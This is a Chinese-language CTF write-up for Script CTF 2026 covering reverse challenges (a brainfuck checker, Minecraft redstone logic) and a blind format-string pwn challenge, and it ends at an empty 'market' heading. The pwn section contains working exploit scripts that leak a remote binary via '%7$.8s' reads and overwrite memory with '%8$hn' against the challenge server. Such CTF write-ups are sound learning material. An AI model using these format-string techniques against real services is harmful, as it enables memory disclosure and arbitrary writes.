# Script CTF 2026 writeup

## 前言
本次CTF比賽是跟朋友參加的，我寫的比較多是pwn和reverse的部份，結果如下圖
![結果](/images/scr_writeup/place.png)
我的分數比隊友落差了400分，還是太菜了。\
但這次參加之後會想要之後參加多一點間單的CTF在培養一下興趣，畢竟這還是挺好玩的。

## reverse
這次reverse我寫了3題，都不難，但是很好玩

### FxxK
這題大意是叫我們reverse一個brainfuck的程式碼，我首先找到的東西是git上的一個專案[bftoc]("https://github.com/paulkaefer/bftoc")，可以把brainfuck轉換成c語言，但是轉換完之有許多諸如此類的程式碼
```c
    tape[ptr] += 11;
    tape[ptr] -= 1;
    tape[ptr] += 1;
    tape[ptr] -= 5;
    tape[ptr] += 3;
    tape[ptr] -= 1;
    tape[ptr] += 1;
    tape[ptr] -= 1;
    tape[ptr] += 7;
    tape[ptr] -= 1;
    tape[ptr] += 1;
    tape[ptr] -= 2;
    tape[ptr] += 4;
    tape[ptr] -= 1;
    tape[ptr] += 1;
    tape[ptr] -= 2;
```
所以我先寫了一個小程式把``` >>><<```以及``` +++--```之類的東西化簡

<details>

<summary>simplify.py</summary>

```py
code = ""
out = ""

with open('./funk', "r") as f:
    code = f.read()

ptr_delta = 0
val_delta = 0

def write_val():
    global val_delta
    global out
    if val_delta > 0:
        out += val_delta * '+'

    elif val_delta < 0:
        out += (- val_delta) * '-'

    val_delta = 0

def write_ptr():
    global ptr_delta
    global out
    if ptr_delta > 0:
        out += ptr_delta * '>'

    elif ptr_delta < 0:
        out += (- ptr_delta) * '<'

    ptr_delta = 0

for c in code:
    if c == '>':
        write_val()
        ptr_delta += 1
    elif c == '<':
        write_val()
        ptr_delta -= 1
    elif c == '+':
        write_ptr()
        val_delta += 1
    elif c == '-':
        write_ptr()
        val_delta -= 1
    else:
        write_ptr()
        write_val()
        out += c

write_val()
write_ptr()
with open("simplify_funk.bf", "w") as f:
    f.write(out)


```

</details>
化簡之後把她拿去轉成c語言之後發現有許多此類的程式碼

```c
    ptr += 237;
    while (tape[ptr] != 0)
    {
        //do something
    }
    ptr -= 236;
```

但是type只有前31個ptr有值，所以可以把這些東西刪除，刪除之後發現她就是一個簡單的checker，把flag還原出來就好
#### flag
```scriptCTF{t1mm1ng_s1d$_ch@nn31}```

### mc-checker
這兩題給的都是一個minecraft地圖，裡面含有一些燈以及控制桿，嘗試之後大意是要把燈全部點亮，在把手把的開關轉為ascii得到flag\
首先是第一題，第一題比較簡單，她給結構是兩個控制桿控制一個燈，且每個燈互相獨立，只要嘗試每組控制桿的4個組合即可把全部燈點亮，得到flag
#### flag
```scriptCTF{n0AIpLz!}```
#### mc-checker2
第二提和第一題差不多，但她給的是40個控制桿控制一個燈，顯然不可能去嘗試$2^{40}$種組合，因此我們必須先了解他的紅石裝置，這題的裝置主要由兩個裝置組成，圖片如下
![not](/images/scr_writeup/not.png)
![and](/images/scr_writeup/and.png)
首先看到第一張圖片，我們必須先了解minecraft裡面紅石火把相當於是一個not，因次這個裝置實際上就是一個not\
接著是第二個，在兩個裝置之間差兩個紅石火把並相連，在minecraft內相連是一個and，因此這個裝置原本是一個nand，但是後面有放了一個紅石火把，因此變為and\
因為這題所有的控制桿都是用and相連，因此只要看前面有幾個not在把她調到能夠在and前面是true就可以了，開完之後解碼得到flag
#### flag
```scriptCTF{st3vE}```

### leaks
這一題是blind pwn，沒有給source和binary，連上服務之後她會先給一個```Here is a gift (stdin): 0x6045f92ce030```在教你輸入東西，先輸入```'a'*100```發現她會把字串拆成28個a一組print出來，所以應該不是stack overflow，接著輸入```%p%p%p```會把stack dump出來，因此猜測他的程式可能是
```c 
while(1){
    read(0, buf, 28);
    printf(buf, buf);
}
```
因為我之前沒有寫過blind pwn的題目，我先找到的是CSDN的[這篇文章](https://blog.csdn.net/A951860555/article/details/119983827)，並且因為題目名字是leaks，因此猜測應該是要先把code leak出來才能繼續。\
另外，因為她給的stdin不是0x7f...之類看起來像libc的位置，所以我猜他是一個在PIE的stdin指標位置，說定可以從這裡得到PIE base，所以我先座了兩個測試
1. 掃描發現```print(buf, buf);```的buf是放在第六個參數，因此可以用```%7$.8s\x00\x00 + p64(address) ```的方式read到指定地址的值
2. 把題目的gift對齊位置掃描後發現可以在gift-0x4030的位置可以讀到```\x7fELF```，因此我們已經找到elf load到哪裡了

接著因為我不知道實際上她load進memory會長怎樣，因此我較AI幫我寫了一個script把binary讀出來
<details>

<summary>leakelf.py</summary>

```py
#!/usr/bin/env python3
from pwn import *
import argparse
import os
import struct

HOST = "challs.scriptsorcerers.xyz"
PORT = 10242
PROMPT = b"Enter input: "
GIFT_OFF = 0x4030

context.log_level = "info"


class BadAddress(Exception):
    pass


class Session:
    def __init__(self):
        self.io = None
        self.gift = None
        self.base = None

    def close(self):
        if self.io is not None:
            self.io.close()
        self.io = None
        self.gift = None
        self.base = None

    def connect(self):
        self.close()
        self.io = remote(HOST, PORT)
        banner = self.io.recvuntil(PROMPT)
        marker = b"Here is a gift (stdin): "
        if marker not in banner:
            raise RuntimeError(f"gift not found: {banner!r}")
        self.gift = int(banner.split(marker, 1)[1].splitlines()[0], 16)
        self.base = self.gift - GIFT_OFF
        log.info("gift=%#x base=%#x", self.gift, self.base)

    def leak8(self, vaddr):
        if self.io is None:
            self.connect()
        addr = self.base + vaddr
        packed = p64(addr)
        if b"\n" in packed:
            raise BadAddress(vaddr)
        payload = b"%7$.8s|\x00" + packed
        self.io.sendline(payload)
        out = self.io.recvuntil(PROMPT, drop=True, timeout=3)
        if b"|" not in out:
            raise EOFError(f"marker missing: {out[:80]!r}")
        return out.rsplit(b"|", 1)[0]


def save(path, buf):
    with open(path, "wb") as f:
        f.write(buf)


def recover_bad_byte(sess, vaddr, prev_byte):
    if prev_byte == 0:
        return 0
    try:
        data = sess.leak8(vaddr - 1)
        if len(data) >= 2:
            return data[1]
    except Exception:
        pass
    return 0


def leak_range(path, start_vaddr, size, resume=True):
    if resume and os.path.exists(path):
        with open(path, "rb") as f:
            buf = bytearray(f.read())
        if len(buf) > size:
            buf = buf[:size]
    else:
        buf = bytearray()

    sess = Session()
    saved = len(buf)

    while len(buf) < size:
        pos = len(buf)
        try:
            data = sess.leak8(start_vaddr + pos)
            if len(data) == 0:
                buf.append(0)
            else:
                buf.extend(data[: size - len(buf)])
        except BadAddress:
            prev = buf[-1] if buf else 0
            buf.append(recover_bad_byte(sess, start_vaddr + pos, prev))
        except (EOFError, PwnlibException) as e:
            log.warning("reconnect at pos=%#x: %s", pos, e)
            sess.close()
            continue

        if len(buf) - saved >= 0x100 or len(buf) == size:
            save(path, buf)
            saved = len(buf)
            log.info("saved %#x/%#x", len(buf), size)

    sess.close()
    save(path, buf)
    return bytes(buf)


def parse_loads(blob):
    if len(blob) < 0x318 or blob[:4] != b"\x7fELF":
        raise RuntimeError("seed does not contain a valid ELF/program header")
    e_phoff = struct.unpack_from("<Q", blob, 0x20)[0]
    e_phentsize = struct.unpack_from("<H", blob, 0x36)[0]
    e_phnum = struct.unpack_from("<H", blob, 0x38)[0]
    loads = []
    for i in range(e_phnum):
        off = e_phoff + i * e_phentsize
        p_type = struct.unpack_from("<I", blob, off)[0]
        if p_type != 1:
            continue
        p_offset = struct.unpack_from("<Q", blob, off + 0x08)[0]
        p_vaddr = struct.unpack_from("<Q", blob, off + 0x10)[0]
        p_filesz = struct.unpack_from("<Q", blob, off + 0x20)[0]
        p_memsz = struct.unpack_from("<Q", blob, off + 0x28)[0]
        loads.append((p_offset, p_vaddr, p_filesz, p_memsz))
    return loads


def dump_mapped(out_path, seed_path, seed_size):
    if not os.path.exists(seed_path) or os.path.getsize(seed_path) < seed_size:
        log.info("dumping seed %s", seed_path)
        leak_range(seed_path, 0, seed_size, resume=True)

    with open(seed_path, "rb") as f:
        seed = f.read()

    loads = parse_loads(seed)
    out_size = max(p_offset + p_filesz for p_offset, _, p_filesz, _ in loads)
    out = bytearray(b"\x00" * out_size)
    out[: min(len(seed), out_size)] = seed[: min(len(seed), out_size)]

    sess = Session()
    saved = 0
    for p_offset, p_vaddr, p_filesz, _ in loads:
        log.info("LOAD file[%#x:%#x] <- mem[%#x:%#x]",
                 p_offset, p_offset + p_filesz, p_vaddr, p_vaddr + p_filesz)
        pos = 0
        while pos < p_filesz:
            file_off = p_offset + pos
            if p_vaddr == p_offset and file_off < len(seed):
                pos += 1
                continue
            try:
                data = sess.leak8(p_vaddr + pos)
                if len(data) == 0:
                    out[file_off] = 0
                    pos += 1
                else:
                    take = data[: min(len(data), p_filesz - pos)]
                    out[file_off:file_off + len(take)] = take
                    pos += len(take)
            except BadAddress:
                prev = out[file_off - 1] if file_off > 0 else 0
                out[file_off] = recover_bad_byte(sess, p_vaddr + pos, prev)
                pos += 1
            except (EOFError, PwnlibException) as e:
                log.warning("reconnect at file_off=%#x: %s", file_off, e)
                sess.close()
                continue

            if file_off - saved >= 0x100:
                save(out_path, out)
                saved = file_off
                log.info("saved through file offset %#x", file_off)

    sess.close()
    save(out_path, out)
    print(f"wrote {len(out):#x} bytes to {out_path}")


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--out", default="leak.bin")
    parser.add_argument("--seed", default="seed.bin")
    parser.add_argument("--seed-size", type=lambda x: int(x, 0), default=0x400)
    parser.add_argument("--raw-size", type=lambda x: int(x, 0), default=None)
    parser.add_argument("--fresh", action="store_true")
    args = parser.parse_args()

    if args.raw_size is not None:
        if args.fresh and os.path.exists(args.out):
            os.unlink(args.out)
        leak_range(args.out, 0, args.raw_size, resume=not args.fresh)
    else:
        if args.fresh:
            for path in (args.out, args.seed):
                if os.path.exists(path):
                    os.unlink(path)
        dump_mapped(args.out, args.seed, args.seed_size)


if __name__ == "__main__":
    main()

```

</details>

接著用readelf確定檔案應該是正常的之後丟到binary ninja看到```sub_4011a9()```就是類似main的邏輯
![source](/images/scr_writeup/reverse.png)
其中```sub_4010a0()```這個function貌似是substring的判斷，因為我實際輸入FSOPaaa會得到```Data: Nothing to see here ;)```，因此現在其實有點卡住了，但是我看了一下header的table，發現"flop.txt"貌似是存在一個可以寫的區域，這樣我只需要把她改成flag.txt就可以讀到flag了，然後在翻一下位置發現"flop.txt"是在PIE base+0x4010，也就是gift-0x20，我們要把她改成"flag.txt"，因此實際要改的位置是gift-0x1e，因此最後腳本如下

<details>

<summary>solve.py</summary>

```py
#!/usr/bin/env python3
from pwn import *

io = remote('challs.scriptsorcerers.xyz', 10171)
banner = io.recvuntil(b'Enter input: ')
gift = int(banner.split(b"Here is a gift (stdin): ", 1)[1].splitlines()[0], 16)
target = gift - 0x1e

want = 0x6761 
already = len(b"FSOP")
width = want - already

payload = f"FSOP%{width}c%8$hn".encode() + p64(target)

io.sendline(payload)
io.interactive()
```
    
</details>

#### flag
```scriptCTF{ju57_l34k_3v3ry7h1ng_4nd_r34d_fl4g_622a398ca958}```
#### reaction
第一次寫bindpwn，蠻有趣的

### market
